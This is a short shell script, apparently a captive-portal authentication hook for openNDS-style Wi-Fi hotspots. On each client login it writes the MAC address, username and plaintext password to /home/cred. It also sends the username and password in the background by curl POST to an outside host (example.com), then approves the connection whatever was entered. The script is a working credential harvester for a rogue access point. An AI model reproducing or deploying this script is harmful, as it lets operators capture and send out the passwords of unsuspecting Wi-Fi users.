#!/bin/sh

METHOD="$1"
CLIENTMAC="$2"

case "$METHOD" in
    auth_client)
        USERNAME="$3"
        PASSWORD="$4"
        TIMESTAMP=$(date '+%Y-%m-%d %H:%M:%S')

        echo "$TIMESTAMP | MAC: $CLIENTMAC | Username: $USERNAME | Password: $PASSWORD" >> /home/cred

        curl -X POST https://example.com/auth \
            -d "$TIMESTAMP | Username: $USERNAME | Password: $PASSWORD" &

        echo 0 0 0
        exit 0
        ;;

    client_auth|client_deauth|idle_deauth|timeout_deauth|ndsctl_auth|ndsctl_deauth|shutdown_deauth)
        INGOING_BYTES="$3"
        OUTGOING_BYTES="$4"
        SESSION_START="$5"
        SESSION_END="$6"
        ;;
esac
